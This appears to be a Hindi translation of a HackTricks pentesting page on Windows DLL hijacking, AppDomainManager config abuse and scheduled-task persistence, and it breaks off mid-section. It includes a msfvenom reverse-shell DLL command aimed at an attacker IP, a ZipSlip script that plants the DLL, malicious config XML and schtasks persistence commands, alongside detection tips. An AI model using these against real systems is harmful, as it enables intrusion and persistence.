# DLL Hijacking

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>बुनियादी जानकारी

DLL Hijacking में किसी विश्वसनीय एप्लिकेशन को दुर्भावनापूर्ण DLL लोड करने के लिए प्रभावित किया जाता है। इस शब्द में **DLL Spoofing, Injection, और Side-Loading** जैसी कई तकनीकें शामिल हैं। इसका उपयोग मुख्यतः कोड निष्पादन और स्थायित्व हासिल करने के लिए तथा, अपेक्षाकृत कम मामलों में, विशेषाधिकार बढ़ाने के लिए किया जाता है। यहाँ विशेषाधिकार बढ़ाने पर ध्यान होने के बावजूद, उद्देश्य चाहे जो भी हो, hijacking का तरीका एक जैसा रहता है।

### <span class="translation-source-anchor" id="आम-तकनीकें"></span><span class="translation-source-anchor" id="common-techniques"></span>सामान्य तकनीकें

DLL hijacking के लिए कई तरीके अपनाए जाते हैं; प्रत्येक की प्रभावशीलता इस बात पर निर्भर करती है कि एप्लिकेशन DLL कैसे लोड करता है:<sup>[[4]](#references)</sup>

1. **DLL Replacement**: असली DLL को दुर्भावनापूर्ण DLL से बदलना। मूल DLL की कार्यक्षमता बनाए रखने के लिए वैकल्पिक रूप से DLL Proxying का उपयोग किया जा सकता है।
2. **DLL Search Order Hijacking**: एप्लिकेशन के खोज क्रम का फ़ायदा उठाते हुए दुर्भावनापूर्ण DLL को वैध DLL से पहले आने वाले search path में रखना।
3. **Phantom DLL Hijacking**: ऐसी दुर्भावनापूर्ण DLL बनाना जिसे एप्लिकेशन एक आवश्यक, लेकिन अस्तित्व में न होने वाली DLL समझकर लोड करे।
4. **DLL Redirection**: एप्लिकेशन को दुर्भावनापूर्ण DLL की ओर निर्देशित करने के लिए `%PATH%` या `.exe.manifest` / `.exe.local` फ़ाइलों जैसे खोज पैरामीटर बदलना।
5. **WinSxS DLL Replacement**: WinSxS डायरेक्टरी में वैध DLL को उसकी दुर्भावनापूर्ण प्रति से बदलना। यह तरीका अक्सर DLL side-loading से जुड़ा होता है।
6. **Relative Path DLL Hijacking**: कॉपी किए गए एप्लिकेशन के साथ दुर्भावनापूर्ण DLL को उपयोगकर्ता-नियंत्रित डायरेक्टरी में रखना। यह Binary Proxy Execution तकनीकों से मिलता-जुलता है।

कोई एप्लिकेशन अपना **स्वयं का DLL loader** भी लागू कर सकता है। विशेषाधिकार-प्राप्त प्रोसेस `Libraries` या `Plugins` जैसी चाइल्ड डायरेक्टरी की फ़ाइलों को सूचीबद्ध करके चुनी हुई DLL को किसी सहायक प्रोग्राम को दे सकता है। यह सामान्य Windows DLL search order से स्वतंत्र रूप से होता है। यदि कोई दूसरा अकाउंट ठीक उसी डायरेक्टरी में फ़ाइलें बना सकता है, तो इसे जाँच के लिए एक संकेत मानें: प्रोसेस की पहचान, डायरेक्टरी की प्रभावी ACL, फ़ाइल चुनने का नियम और ऐसे load operation की पुष्टि करें जिसे ट्रिगर किया जा सके। किसी executable के बगल में लिखी जा सकने वाली डायरेक्टरी का होना यह साबित नहीं करता कि प्रोसेस वहाँ से DLL लोड करता है।

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>इंस्टॉलेशन के बाद PE import grafting

पारंपरिक side-loading में विश्वसनीय PE अपरिवर्तित रहता है और DLL नाम के समाधान को प्रभावित किया जाता है। इसके विपरीत, **Import grafting** उस PE को बदलता है जिसे विश्वसनीय प्रोग्राम पहले से लोड करता है। हमलावर अपनी नियंत्रित DLL के लिए एक import descriptor और उससे जुड़ी lookup/IAT प्रविष्टियाँ जोड़ता है। जब Windows उस dependency को क्रमिक रूप से resolve करता है, तो वह जोड़ी गई DLL को map करता है और उसका initialization code सामान्यतः वैध प्रोसेस के भीतर चलाता है। यह डिस्क पर मौजूद PE में बदलाव है, न कि किसी सक्रिय IAT function pointer को runtime hook से बदलने वाली प्रक्रिया।<sup>[[31]](#references)[[32]](#references)</sup>

बदला गया PE उपयोगकर्ता या Task Scheduler द्वारा लॉन्च किया जाने वाला executable न होकर बीच में लोड होने वाली vendor DLL भी हो सकता है। फिर से इस्तेमाल की जा सकने वाली प्रक्रिया इस प्रकार है:<sup>[[32]](#references)</sup>

1. वैध executable और उसकी dependencies को हमलावर-नियंत्रित डायरेक्टरी में कॉपी करें।
2. किसी एक dependency की import संरचनाओं में बदलाव करें ताकि वे दुर्भावनापूर्ण DLL को संदर्भित करें, जबकि उस dependency के अपेक्षित exports और सामान्य व्यवहार बने रहें।
3. वैध executable को शुरू करने के लिए autorun या scheduled task कॉन्फ़िगर करें। loader बदली हुई dependency और फिर नई import की गई DLL को map करता है। task की सूची बनाने के बारे में जानकारी के लिए [Autoruns से विशेषाधिकार बढ़ाना](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) देखें।
4. अधिक समय या संसाधन लेने वाले काम `DllMain` से बाहर रखें; देखे गए loader ने एक worker thread बनाया और उसमें चरणबद्ध decryption जारी रखा।

जब vendor package साफ़ हो और import में बदलाव इंस्टॉलेशन के बाद किया गया हो, तो यह vendor-स्तरीय supply-chain compromise से अलग होता है। staged डायरेक्टरी में केवल host EXE नहीं, बल्कि हर module की जाँच करें: किसी ज्ञात सही इंस्टॉलेशन से dependencies की import सूचियों और hashes की तुलना करें, signatures सत्यापित करें, और `C:\ProgramData` जैसे अप्रत्याशित, लिखे जा सकने वाले स्थानों से लॉन्च होने वाली vendor binaries की जाँच करें। ऐसी डायरेक्टरी में कॉपी किए गए crash reporter या updater की ओर संकेत करने वाला scheduled task जाँच आगे बढ़ाने के लिए विशेष रूप से उपयोगी सुराग है।<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager hijacking (`<exe>.config` + हमलावर की assembly)

किसी विश्वसनीय **.NET Framework** प्रोसेस से हमलावर का कोड लोड कराने का एकमात्र तरीका पारंपरिक DLL sideloading नहीं है। यदि लक्षित executable एक **managed** एप्लिकेशन है, तो CLR उस executable के नाम पर रखी **एप्लिकेशन कॉन्फ़िगरेशन फ़ाइल** भी देखता है, उदाहरण के लिए `Setup.exe.config`। यह फ़ाइल एक कस्टम **AppDomainManager** परिभाषित कर सकती है। यदि config, EXE के बगल में रखी हमलावर-नियंत्रित assembly की ओर संकेत करता है, तो CLR उसे **एप्लिकेशन का सामान्य कोड चलने से पहले** लोड करता है और वह कोड विश्वसनीय प्रोसेस के भीतर चलता है।<sup>[[24]](#references)</sup>

Microsoft की .NET Framework configuration schema के अनुसार, कस्टम manager का उपयोग होने के लिए `<appDomainManagerAssembly>` और `<appDomainManagerType>` दोनों का मौजूद होना आवश्यक है।<sup>[[16]](#references)[[17]](#references)</sup>

न्यूनतम config:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

न्यूनतम प्रबंधक:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

व्यावहारिक नोट्स:
- यह तकनीक **.NET Framework के लिए विशिष्ट** है। यह CLR के config parsing पर निर्भर करती है, Win32 DLL search order पर नहीं।
- होस्ट वास्तव में एक **managed EXE** होना चाहिए। त्वरित जाँच के लिए `sigcheck -m target.exe` या `corflags target.exe` चलाएँ, या PE metadata में **CLR Runtime Header** की जाँच करें।
- config फ़ाइल का नाम executable के नाम से बिल्कुल मेल खाना चाहिए (`<binary>.config`) और यह आमतौर पर **EXE के बगल में** होती है।
- यह **हस्ताक्षरित Microsoft/vendor binaries** के साथ उपयोगी है, क्योंकि विश्वसनीय EXE अपरिवर्तित रहता है, जबकि दुर्भावनापूर्ण managed assembly उसी process में निष्पादित होती है।
- यदि आपके पास पहले से लिखने योग्य installer/update directory है, तो AppDomainManager hijacking को **पहले चरण** के रूप में इस्तेमाल किया जा सकता है। इसके बाद के चरणों के लिए पारंपरिक DLL sideloading या reflective loading का उपयोग किया जा सकता है।

### <span class="translation-source-anchor" id="configuration-file-gadget-के-रूप-में-signed-appdomainmanager-type"></span><span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>कॉन्फ़िगरेशन-फ़ाइल गैजेट के रूप में हस्ताक्षरित AppDomainManager type

ऊपर बताया गया सामान्य AppDomainManager config hijack हमलावर की assembly की ओर संकेत करता है। .NET Framework का एक अलग तरीका **हस्ताक्षरित assembly** का उपयोग करता है, जिसे होस्ट के साथ रखा गया हो या जो अन्यथा उपलब्ध हो, और जिसका manager type हमलावर के नियंत्रण वाली सहायक फ़ाइलों का डेटा पढ़ता हो। हमलावर को फिर भी managed होस्ट की बगल वाली `.exe.config` और द्वितीयक फ़ाइलों पर नियंत्रण चाहिए; चुनी गई assembly पर हस्ताक्षर होने से उसका configuration input सुरक्षित नहीं हो जाता। config तंत्र AppDomainManager का स्थापित व्यवहार है, जबकि नीचे दिखाई गई हस्ताक्षरित type की श्रृंखला NetamLoader के विश्लेषण में देखी गई थी।<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

इस श्रृंखला में, configuration `Microsoft.HostIntegration.Connectors` से `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` चुनता है। initialization के दौरान यह application directory में `fabric.config` खोजता है। एक `customType` entry में `System.Resources.ResXResourceSet` निर्दिष्ट होता है और उसके constructor argument के रूप में `Resources.resx` दिया जाता है। इस तरह हमलावर द्वारा बनाई गई manager DLL उपलब्ध कराए बिना resource parser तक पहुँचा जाता है। इसके लिए आवश्यक है कि AppFabric से संबंधित हस्ताक्षरित assembly और नामित framework classes लक्ष्य पर उपलब्ध हों; यह किसी भी managed EXE का सार्वभौमिक गुण नहीं है।<sup>[[35]](#references)</sup> कॉन्फ़िगर किए गए AppDomainManager के लिए application का full-trust होना भी आवश्यक है; अन्यथा CLR `TypeLoadException` उत्पन्न करता है।<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

`Resources.resx` की सामग्री केवल एक डेटा फ़ाइल नहीं, बल्कि deserialization sink है; [RESX से BinaryFormatter और XAML तक](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml) देखें। रिपोर्ट किए गए चरण में, XAML loader ने अपनी AES key **पूरी host command line को lowercase में बदलने के बाद** उसके SHA-256 hash से निकाली और decoded blob के पहले 16 bytes को अपने IV के रूप में इस्तेमाल किया। इसलिए फ़ाइलों को किसी अलग command line के साथ दोबारा चलाने पर अगला XAML load होने से पहले ही decryption विफल हो जाता है।<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="downloader--scheduled-task-bootstrap-के-रूप-में-appdomainmanager"></span><span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>Downloader और scheduled-task bootstrap के रूप में AppDomainManager

एक व्यावहारिक घुसपैठ पैटर्न में विश्वसनीय managed EXE के साथ एक दुर्भावनापूर्ण `*.config` और एक दुर्भावनापूर्ण AppDomainManager DLL रखी जाती है, जो केवल एक **छोटे bootstrapper** के रूप में काम करती है:<sup>[[25]](#references)</sup>

1. उपयोगकर्ता `%USERPROFILE%\Downloads` जैसी विश्वसनीय लगने वाली जगह से किसी signed .NET installer या updater को चलाता है।
2. साथ मौजूद config के कारण CLR, वैध app logic शुरू होने **से पहले** हमलावर की assembly load करता है।
3. दुर्भावनापूर्ण manager एक **path gate** लागू करता है (उदाहरण के लिए, केवल तभी आगे बढ़ता है जब host EXE `Downloads` से चल रहा हो, और दूसरे चरण को केवल `%LOCALAPPDATA%` से चलने देता है)।
4. यदि जाँच सफल होती है, तो वह वास्तविक payload को `%LOCALAPPDATA%\PerfWatson2.exe` जैसे उपयोगकर्ता द्वारा लिखे जा सकने वाले path पर download करता है और scheduled task के ज़रिए persistence स्थापित करता है।

यह variant क्यों महत्वपूर्ण है:
- Signed host EXE अपरिवर्तित रहता है, इसलिए केवल मुख्य binary का hash जाँचने वाली triage प्रक्रिया समझौते का पता लगाने से चूक सकती है।
- साधारण **path-based anti-analysis** आम है: ZIP/EXE/DLL की तिकड़ी को Desktop, Temp या किसी sandbox path पर ले जाने से जानबूझकर यह chain टूट सकती है।
- पहले चरण की AppDomainManager DLL छोटी और कम शोर वाली रह सकती है, जबकि वास्तविक implant बाद में लाया जाता है।

इस पैटर्न के साथ अक्सर देखा जाने वाला न्यूनतम persistence उदाहरण:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

नोट:
- ` /rl highest` का अर्थ उस उपयोगकर्ता/सेशन के लिए **उपलब्ध सर्वोच्च** स्तर है; यह अपने आप में SYSTEM स्तर तक पहुँच की गारंटी नहीं देता।
- हालाँकि ऑपरेटर अक्सर इन दोनों तकनीकों को साथ इस्तेमाल करते हैं, इस तकनीक को क्लासिक missing-DLL search-order hijacking के बजाय **.NET config के दुरुपयोग से निष्पादन और स्थायित्व** के रूप में वर्गीकृत करना अक्सर अधिक उचित होता है।

पता लगाने के संकेत:
- **ZIP से निकाली गई फ़ाइलों के पथों**, `Downloads`, `%TEMP%`, या उपयोगकर्ता द्वारा लिखे जा सकने वाले अन्य फ़ोल्डरों से चलाए गए signed .NET executables, जिनके साथ उसी स्थान पर **मौजूद** `<exe>.config` हो।
- नए scheduled tasks, जिनका action `%LOCALAPPDATA%`, `%APPDATA%`, या `Downloads` की ओर इशारा करता हो और जिनके नाम browser/vendor updaters जैसे लगते हों।
- कम समय तक चलने वाली managed bootstrap processes, जो तुरंत एक और EXE डाउनलोड करती हैं और फिर `schtasks.exe` शुरू करती हैं।
- ऐसे samples, जो executable का पथ अपेक्षित user-profile directory से मेल न खाने पर जल्दी बंद हो जाते हैं।

### <span class="translation-source-anchor" id="sideload-chain-को-फिर-से-launch-करने-के-लिए-किसी-मौजूदा-scheduled-task-को-hijack-करना"></span><span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>sideload chain को फिर से चलाने के लिए मौजूदा scheduled task को hijack करना

स्थायित्व के लिए, केवल **नया task बनाने** पर ध्यान न दें। कुछ intrusion sets तब तक प्रतीक्षा करते हैं जब तक कोई वैध installer एक **सामान्य updater task** नहीं बना देता। फिर वे **task का action बदल देते हैं**, ताकि उसका मौजूदा नाम, author और trigger रक्षकों को परिचित लगते रहें।

दोबारा इस्तेमाल की जा सकने वाली प्रक्रिया:
1. वैध software को install/run करें और उस task की पहचान करें जिसे वह सामान्यतः बनाता है।
2. task XML को export करें और मौजूदा `<Exec><Command>` / `<Arguments>` मान नोट करें।<sup>[[23]](#references)</sup>
3. केवल action बदलें, ताकि task उपयोगकर्ता द्वारा लिखी जा सकने वाली staging directory से आपके **विश्वसनीय host EXE** को शुरू करे, जो फिर वास्तविक payload को side-load या AppDomain-load करे।
4. नया, स्पष्ट रूप से दिखाई देने वाला persistence artifact बनाने के बजाय उसी task नाम को फिर से register करें।

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

यह अधिक गुप्त क्यों है:
- टास्क का नाम फिर भी वैध लग सकता है (उदाहरण के लिए, किसी vendor का updater)।
- इसे **Task Scheduler service** शुरू करती है, इसलिए parent/ancestor सत्यापन में अक्सर `explorer.exe` के बजाय अपेक्षित scheduling chain दिखाई देती है।
- केवल **नए टास्क नामों** की तलाश करने वाली DFIR टीमें ऐसे टास्क को चूक सकती हैं जिसका पंजीकरण पहले से मौजूद था, लेकिन जिसका action अब `%LOCALAPPDATA%`, `%APPDATA%`, या हमलावर के नियंत्रण वाले किसी अन्य path की ओर इशारा करता है।

तेज़ी से जाँच शुरू करने के तरीके:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- `C:\Windows\System32\Tasks\*` XML और `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` metadata की तुलना baseline से करें।
- जब **vendor के updater जैसा दिखने वाला टास्क** **ऐसी directories से execute हो जिनमें उपयोगकर्ता लिख सकता है**, या पास में मौजूद `*.config` फ़ाइल के साथ किसी .NET EXE को शुरू करे, तो alert जारी करें।

> [!TIP]
> DLL sideloading के ऊपर HTML staging, AES-CTR configs, और .NET implants की परतें जोड़ने वाली चरण-दर-चरण chain के लिए नीचे दिया गया workflow देखें।

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="service-command-line-से-side-loaded-stage-को-bind-करना"></span><span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Side-loaded stage को service command line से बाँधना

Side-loaded DLL को केवल अपेक्षित host EXE और DLL नाम से अधिक की आवश्यकता हो सकती है। Mandiant ने ऐसे loader का वर्णन किया है जो payload decryption को command-line argument और उसके host executable के नाम से बाँधता है।<sup>[[33]](#references)</sup> बाद की एक service-backed chain में, कॉपी किए गए वैध host ने पास में मौजूद `mscoree.dll` को लोड किया, जिसने `LockClrVersion` को export किया और service argument तथा host executable के basename से AES-128 key निकालने के बाद ही अपने embedded stage को decrypt किया। प्रत्येक input को 16 bytes तक छोटा किया गया या NUL से pad किया गया; bytewise key `argument XOR embedded_key XOR executable_basename` थी, फिर payload को padding के बिना AES-CBC से decrypt किया गया। Host का नाम बदलने या उसे अपेक्षित argument के बिना शुरू करने से key बदल जाती है और इस stage का decrypt होना रुक जाता है, भले ही DLL लोड हो जाए। इस variant को पुनः बनाते या उसका विश्लेषण करते समय सटीक command-line argument और basename बनाए रखें।<sup>[[34]](#references)</sup>

यह **सामान्य DLL side-loading के ऊपर जोड़ा गया payload gate है**, न कि कोई नया DLL search-order नियम या अपने आप में privilege-escalation primitive। परिणामी privilege level service के security context से निर्धारित होता है। [GitHub issue/file C2 workflow](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) बाद के transport का अलग से वर्णन करता है।<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="missing-dlls-ढूँढना"></span><span class="translation-source-anchor" id="finding-missing-dlls"></span>गुम DLLs ढूँढना

किसी सिस्टम में गुम Dlls खोजने का सबसे आम तरीका sysinternals का [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) चलाना और **इन 2 फ़िल्टरों को** **सेट करना** है:

![सामान्य तकनीकें - गुम DLLs ढूँढना: किसी system में गुम DLLs ढूँढने का सबसे आम तरीका sysinternals का procmon चलाना और निम्नलिखित 2 filters सेट करना है](<../../../images/image (961).png>)

![सामान्य तकनीकें - गुम DLLs ढूँढना: किसी system में गुम DLLs ढूँढने का सबसे आम तरीका sysinternals का procmon चलाना और निम्नलिखित 2 filters सेट करना है](<../../../images/image (230).png>)

और केवल **File System Activity** दिखाएँ:

![सामान्य तकनीकें - गुम DLLs ढूँढना: और केवल File System Activity दिखाएँ](<../../../images/image (153).png>)

यदि आप **सामान्य रूप से गुम DLLs** ढूँढ रहे हैं, तो इसे **कुछ सेकंड** तक **चलने दें**।\
यदि आप **किसी विशिष्ट executable में गुम DLL** ढूँढ रहे हैं, तो **"Process Name" "contains" `<exec name>`** जैसा एक और filter सेट करें, executable चलाएँ और events capture करना बंद कर दें।<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="missing-dlls-का-शोषण"></span><span class="translation-source-anchor" id="exploiting-missing-dlls"></span>गुम DLLs का फायदा उठाना

Privileges बढ़ाने के लिए ऐसी **DLL ढूँढें जिसे कोई privileged process लोड करने की कोशिश करता है** और जिसके स्थान पर आप लिख सकते हैं। ऐसा तब हो सकता है जब आपका नियंत्रण किसी ऐसी directory पर हो जिसे वैध DLL वाली directory से पहले खोजा जाता है, या जब अनुरोधित DLL मौजूद न हो और आप खोजी जाने वाली directories में से किसी एक में लिख सकते हों।

### <span class="translation-source-anchor" id="dll-search-order"></span>Dll खोज क्रम

**इसके भीतर** [**Microsoft दस्तावेज़**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **आप जान सकते हैं कि Dlls विशेष रूप से कैसे लोड की जाती हैं।**

**Windows applications** DLLs खोजने के लिए एक विशेष क्रम में **पहले से निर्धारित search paths** का पालन करती हैं। DLL hijacking की समस्या तब पैदा होती है जब किसी हानिकारक DLL को रणनीतिक रूप से इनमें से किसी directory में रखा जाता है, ताकि वह प्रामाणिक DLL से पहले लोड हो जाए। इसे रोकने का एक उपाय यह सुनिश्चित करना है कि application आवश्यक DLLs को संदर्भित करते समय absolute paths का उपयोग करे।

नीचे आप **32-bit systems पर DLL खोज क्रम** देख सकते हैं:

1. वह directory जहाँ से application लोड हुई।
2. System directory। इस directory का path पाने के लिए [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) function का उपयोग करें।(_C:\Windows\System32_)
3. 16-bit system directory। इस directory का path प्राप्त करने वाला कोई function नहीं है, लेकिन इसे खोजा जाता है। (_C:\Windows\System_)
4. Windows directory। इस directory का path पाने के लिए [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) function का उपयोग करें।
   1. (_C:\Windows_)
5. वर्तमान directory।
6. PATH environment variable में सूचीबद्ध directories। ध्यान दें कि इसमें **App Paths** registry key द्वारा निर्दिष्ट per-application path शामिल नहीं है। DLL search path की गणना करते समय **App Paths** key का उपयोग नहीं किया जाता।

**SafeDllSearchMode** सक्षम होने पर यह **डिफ़ॉल्ट** खोज क्रम है। इसे अक्षम करने पर वर्तमान directory दूसरे स्थान पर आ जाती है। इस सुविधा को अक्षम करने के लिए **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** registry value बनाएँ और इसे 0 पर सेट करें (डिफ़ॉल्ट रूप से यह सक्षम है)।

यदि [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) function को **LOAD_WITH_ALTERED_SEARCH_PATH** के साथ call किया जाता है, तो खोज उस executable module की directory से शुरू होती है जिसे **LoadLibraryEx** लोड कर रहा है।

अंत में, किसी DLL को नाम के बजाय absolute path से लोड किया जा सकता है। उस स्थिति में, Windows स्वयं DLL के लिए केवल उसी path पर देखता है; नाम से अनुरोधित dependencies फिर भी लागू खोज क्रम का पालन करती हैं।

खोज क्रम को बदलने के अन्य तरीके भी हैं, लेकिन मैं उन्हें यहाँ नहीं समझाऊँगा।

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>किसी भी फ़ाइल को लिखने की क्षमता को गुम-DLL hijack से जोड़ना

**संबंधित तकनीक:** [privileged remediation के विरुद्ध oplock-gated mount-point switching](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation)।

1. उन DLL नामों को इकट्ठा करने के लिए **ProcMon** filters (`Process Name` = target EXE, `Path` का अंत `.dll` से हो, `Result` = `NAME NOT FOUND`) का उपयोग करें जिन्हें process खोजता है, लेकिन ढूँढ नहीं पाता।<sup>[[14]](#references)</sup>
2. यदि binary किसी **schedule/service** पर चलती है, तो उन नामों में से किसी एक वाली DLL को **application directory** (खोज क्रम की entry #1) में रखने पर वह अगली बार execution के समय लोड हो जाएगी। एक .NET scanner के मामले में process ने `C:\Program Files\dotnet\fxr\...` से वास्तविक कॉपी लोड करने से पहले `C:\samples\app\` में `hostfxr.dll` खोजी थी।
3. किसी भी export के साथ payload DLL (उदाहरण के लिए, reverse shell) बनाएँ: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`।
4. यदि आपका primitive **ZipSlip-शैली की मनचाही जगह लिखने की क्षमता** है, तो ऐसी ZIP बनाएँ जिसकी entry extraction dir से बाहर निकल जाए, ताकि DLL app folder में पहुँचे:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. आर्काइव को निगरानी किए जा रहे इनबॉक्स/शेयर तक पहुँचाएँ; जब निर्धारित टास्क प्रक्रिया को फिर से शुरू करेगा, तो वह दुर्भावनापूर्ण DLL लोड करके आपके कोड को सर्विस अकाउंट के रूप में चलाएगा।

### <span class="translation-source-anchor" id="arbitrary-file-write-को-missing-dll-hijack-से-जोडना"></span><span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>कॉन्फ़िगरेशन के ज़रिए DLL साइड-लोड डायरेक्टरी में फ़ाइल रखना

सिर्फ़ executable update manifest ही नहीं, बल्कि दूरस्थ स्रोत से प्राप्त **asset configuration** भी यह तय कर सकती है कि क्लाइंट डाउनलोड की गई फ़ाइलें कहाँ सहेजेगा। Windows Sogou Input Method के 16.10 से पहले के प्रभावित रिलीज़ में, `SGTool.exe --appid=scdreg -update` HTTP पर ब्रांडेड डिक्शनरी आइकन का कॉन्फ़िगरेशन प्राप्त करता था। रिस्पॉन्स में AES-256-CBC का उपयोग होता था, जिसकी key और IV `SGTool.exe` में समाहित थीं; इसलिए एन्क्रिप्शन सर्वर को प्रमाणित नहीं करता था। DNS रिज़ॉल्यूशन या HTTP रिस्पॉन्स पर नियंत्रण रखने वाला हमलावर उसकी जगह अपना एन्क्रिप्टेड कॉन्फ़िगरेशन दे सकता था। उसके डाउनलोड URL, उनसे मेल खाते `md5` मान और `icon` डेस्टिनेशन फ़ील्ड एक साथ बदले जा सकते थे; चेकसम फ़ाइलों के विक्रेता से आने की पुष्टि करने के बजाय हमलावर की चुनी हुई फ़ाइलों को मान्य ठहराता था।<sup>[[36]](#references)</sup>

**कॉन्फ़िगरेशन फ़ील्ड → सहेजी गई फ़ाइल → निष्पादन ट्रिगर** का क्रम देखें। इस मामले में, जाली आइकन एंट्रियों ने एक साइन किए हुए executable को `\SogouInput\Components\SogouComMgr.exe` के रूप में और एक DLL को `\SogouInput\Components\libcef.dll` के रूप में सहेजा। बाद में किसी कंपोनेंट के इंस्टॉल या लोड होने पर बदला हुआ मैनेजर शुरू हुआ, जिसने पास रखी DLL लोड की। वैकल्पिक रूप से, वैध मैनेजर `-invoke BizCenterComBundle BizCenterCom` को हैंडल करते समय संस्करण-निर्दिष्ट `\Components\biz_center\<version_number>\` डायरेक्टरी से पहले से रखे गए हेल्पर executable को शुरू कर सकता था; फिर हेल्पर पास की DLL को साइड-लोड करता था। इन रास्तों का एक साथ उपयोग नहीं किया जा सकता: पहला रास्ता उस मैनेजर को बदल देता है जिसकी दूसरे रास्ते को ज़रूरत होती है। दोनों से एप्लिकेशन के काम में बाधा आ सकती है, और कंपोनेंट का नया संस्करण पहले से रखी गई संस्करण-निर्दिष्ट डायरेक्टरी को बायपास कर सकता है। कोड कंपोनेंट के संदर्भ में चलता है; उसे अपने-आप उन्नत विशेषाधिकार नहीं मिलते। संबंधित अप्रमाणित मेटाडेटा/चेकसम सीमा के लिए, [ऑटो-अपडेटर हाइजैकिंग](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system) देखें।<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="rtl_user_process_parametersdllpath-के-जरिए-sideloading-को-बाधय-करना"></span><span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>RTL_USER_PROCESS_PARAMETERS.DllPath के ज़रिए साइड-लोडिंग को बाध्य करना

नई बनाई गई प्रक्रिया के DLL खोज पथ को निश्चित रूप से प्रभावित करने का एक उन्नत तरीका यह है कि ntdll की native APIs से प्रक्रिया बनाते समय RTL_USER_PROCESS_PARAMETERS में DllPath फ़ील्ड सेट की जाए। यहाँ हमलावर के नियंत्रण वाली डायरेक्टरी देने पर, कोई लक्षित प्रक्रिया जो आयात की गई DLL को उसके नाम से खोजती है (पूर्ण पथ के बिना और सुरक्षित लोडिंग फ़्लैग का उपयोग किए बिना), उस डायरेक्टरी से दुर्भावनापूर्ण DLL लोड करने के लिए बाध्य की जा सकती है।

मुख्य विचार
- RtlCreateProcessParametersEx से प्रक्रिया के पैरामीटर बनाएँ और अपनी नियंत्रित फ़ोल्डर की ओर संकेत करने वाला कस्टम DllPath दें (उदाहरण के लिए, वह डायरेक्टरी जहाँ आपका ड्रॉपर/अनपैकर मौजूद है)।
